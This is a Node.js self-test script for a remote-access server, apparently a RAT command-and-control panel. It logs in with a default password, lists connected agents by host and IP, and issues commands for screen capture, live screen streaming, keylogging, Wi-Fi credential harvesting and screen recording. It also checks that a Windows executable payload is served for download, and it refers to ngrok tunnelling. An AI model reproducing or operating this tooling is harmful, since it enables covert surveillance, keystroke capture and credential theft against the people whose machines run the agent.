'use strict';
/*
 * selftest.js ??? end-to-end check of a running server + one live agent.
 *
 *   node selftest.js [baseUrl] [agentId] [password]
 *
 * Defaults: http://127.0.0.1:8080  t1  ykmansot
 *
 * Exercises: login, session listing, sysinfo, screen, live MJPEG, keylog,
 * harvest, record stop->zip blob, file download. Prints one PASS/FAIL line per
 * check and exits non-zero if any check fails.
 */

const http = require('http');
const https = require('https');
const { URL } = require('url');

const BASE = (process.argv[2] || 'http://127.0.0.1:8080').replace(/\/+$/, '');
const AGENT = process.argv[3] || 't1';
const PW = process.argv[4] || 'ykmansot';

const u = new URL(BASE);
const mod = u.protocol === 'https:' ? https : http;
const agent = new mod.Agent({ keepAlive: false });

let cookie = '';
let failures = 0;

function log(ok, name, detail) {
  if (!ok) failures++;
  console.log((ok ? 'PASS ' : 'FAIL ') + name + (detail ? ' ??? ' + detail : ''));
}
function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

// ngrok's free tier serves an interstitial unless this header is present.
const NG = { 'ngrok-skip-browser-warning': 'true' };

function req(method, p, body, opts) {
  return new Promise((resolve, reject) => {
    const headers = Object.assign({}, NG, (opts && opts.headers) || {});
    if (cookie) headers['Cookie'] = cookie;
    let payload = null;
    if (body != null) {
      payload = Buffer.isBuffer(body) ? body : Buffer.from(typeof body === 'string' ? body : JSON.stringify(body));
      headers['Content-Length'] = payload.length;
      if (!headers['Content-Type']) headers['Content-Type'] = 'application/json';
    }
    const r = mod.request({
      protocol: u.protocol, hostname: u.hostname, port: u.port || (u.protocol === 'https:' ? 443 : 80),
      path: p, method, headers, agent,
    }, (res) => {
      const chunks = [];
      res.on('data', c => chunks.push(c));
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks) }));
    });
    r.on('error', reject);
    r.setTimeout((opts && opts.timeout) || 60000, () => { r.destroy(new Error('timeout ' + p)); });
    if (payload) r.write(payload);
    r.end();
  });
}

/* ---------- SSE ---------- */
const events = [];
let sseBuf = '';
function openStream() {
  return new Promise((resolve, reject) => {
    const r = mod.request({
      protocol: u.protocol, hostname: u.hostname, port: u.port || (u.protocol === 'https:' ? 443 : 80),
      path: '/api/stream', method: 'GET', headers: Object.assign({ Cookie: cookie, Accept: 'text/event-stream' }, NG), agent,
    }, (res) => {
      if (res.statusCode !== 200) return reject(new Error('stream status ' + res.statusCode));
      resolve();
      res.on('data', (c) => {
        sseBuf += c.toString('utf8');
        let i;
        while ((i = sseBuf.indexOf('\n\n')) >= 0) {
          const block = sseBuf.slice(0, i);
          sseBuf = sseBuf.slice(i + 2);
          for (const line of block.split('\n')) {
            if (!line.startsWith('data:')) continue;
            try { events.push(JSON.parse(line.slice(5).trim())); } catch {}
          }
        }
      });
    });
    r.on('error', reject);
    r.end();
  });
}
async function waitEvent(pred, ms, label) {
  const end = Date.now() + ms;
  // scan from the beginning: a fast agent can post the event between the
  // command and this call, and the old cursor skipped it
  let seen = 0;
  while (Date.now() < end) {
    for (let i = seen; i < events.length; i++) if (pred(events[i])) return events[i];
    seen = events.length;
    await sleep(100);
  }
  throw new Error('timeout waiting for ' + label);
}

async function cmd(name, args) {
  const r = await req('POST', '/api/cmd', { session: AGENT, name, args: args || {} });
  if (r.status !== 200) throw new Error('cmd ' + name + ' -> ' + r.status + ' ' + r.body.toString().slice(0, 200));
}

async function result(name, ms) {
  return waitEvent(e => e.type === 'result' && e.session === AGENT && (!name || e.name === name), ms || 30000, 'result ' + name);
}

/* ---------- checks ---------- */
(async () => {
  // login
  const login = await req('POST', '/login', 'pw=' + encodeURIComponent(PW), { headers: { 'Content-Type': 'application/x-www-form-urlencoded' } });
  const sc = login.headers['set-cookie'] || [];
  cookie = (sc[0] || '').split(';')[0];
  log(login.status === 302 && cookie.startsWith('remote_auth='), 'login', 'status ' + login.status);

  // sessions
  const sess = await req('GET', '/api/sessions');
  const sj = JSON.parse(sess.body.toString());
  log(!!sj.server && !!sj.server.host, 'sessions.server field');
  const found = (sj.sessions || []).find(s => s.id === AGENT);
  log(!!found, 'agent listed', found ? (found.host + ' / ' + found.ip) : JSON.stringify((sj.sessions || []).map(s => s.id)));
  if (!found) throw new Error('agent not registered; aborting');

  await openStream();
  await sleep(400);

  // sysinfo
  await cmd('sysinfo');
  const si = await result('sysinfo', 60000); // cold WMI can take a while
  log(si.ok && /hostname|user|os/i.test(si.out), 'sysinfo', (si.out || '').split('\n')[0]);

  // screen still
  await cmd('screen');
  const shot = await result('screen', 40000);
  if (shot.blob) {
    const f = await req('GET', '/api/file/' + shot.blob.token);
    const png = f.body.length > 8 && f.body[0] === 0x89 && f.body[1] === 0x50;
    log(f.status === 200 && (png || (f.body[0] === 0xFF && f.body[1] === 0xD8)), 'screen capture', shot.blob.size + ' B');
  } else {
    log(false, 'screen capture', shot.out);
  }

  // live MJPEG
  await cmd('screenstream', { action: 'start', fps: 5 });
  await sleep(1200);
  let liveOk = false, liveDetail = '';
  await new Promise((resolve) => {
    const r = mod.request({
      protocol: u.protocol, hostname: u.hostname, port: u.port || (u.protocol === 'https:' ? 443 : 80),
      path: '/api/live/' + encodeURIComponent(AGENT), method: 'GET', headers: Object.assign({ Cookie: cookie }, NG), agent,
    }, (res) => {
      liveDetail = 'status ' + res.statusCode;
      let buf = Buffer.alloc(0);
      const timer = setTimeout(() => { r.destroy(); resolve(); }, 8000);
      res.on('data', (c) => {
        buf = Buffer.concat([buf, c]);
        if (res.statusCode === 200 && buf.includes(Buffer.from('image/jpeg')) && buf.includes(Buffer.from([0xFF, 0xD8]))) {
          liveOk = true; clearTimeout(timer); r.destroy(); resolve();
        }
      });
      res.on('end', () => { clearTimeout(timer); resolve(); });
    });
    r.on('error', () => {});
    r.end();
  });
  log(liveOk, 'live MJPEG', liveDetail);
  await cmd('screenstream', { action: 'stop' });

  // keylog
  await cmd('keylog', { action: 'start' });
  let notice = true;
  try { await waitEvent(e => e.type === 'event' && e.session === AGENT && e.kind === 'notice', 8000, 'keylog notice'); }
  catch { notice = false; }
  log(notice, 'keylog start notice');
  await sleep(1200);
  await cmd('keylog', { action: 'dump' });
  const kd = await result('keylog', 20000);
  log(kd.ok, 'keylog dump command', (kd.out || '(empty)').slice(0, 40));

  // harvest
  await cmd('creds', { which: 'wifi' });
  const cr = await result('creds', 60000);
  log(cr.ok || /nothing found/i.test(cr.out || ''), 'creds harvest', (cr.out || '').split('\n')[0].slice(0, 60));

  // record
  const rs = await req('POST', '/api/record', { session: AGENT, action: 'start' });
  await cmd('screenstream', { action: 'start', fps: 4 });
  await sleep(2500);
  await cmd('screenstream', { action: 'stop' });
  await sleep(600);
  const re = await req('POST', '/api/record', { session: AGENT, action: 'stop' });
  const rj = JSON.parse(re.body.toString());
  if (rj.ok && rj.blob) {
    const z = await req('GET', '/api/file/' + rj.blob.token);
    const isZip = z.body.length > 4 && z.body[0] === 0x50 && z.body[1] === 0x4B;
    log(isZip, 'record zip', rj.frames + ' frames, ' + rj.blob.size + ' B');
  } else {
    log(rs.status === 200, 'record zip', rj.error || 'no blob');
  }

  // payload download
  const dl = await req('GET', '/dl/remote.exe');
  log(dl.status === 200 && dl.body.length > 1000000 && dl.body[0] === 0x4D && dl.body[1] === 0x5A, '/dl/remote.exe', dl.body.length + ' B');

  console.log(failures ? ('\n' + failures + ' check(s) failed') : '\nall checks passed');
  process.exit(failures ? 1 : 0);
})().catch(e => {
  console.error('FATAL ' + e.message);
  process.exit(2);
});

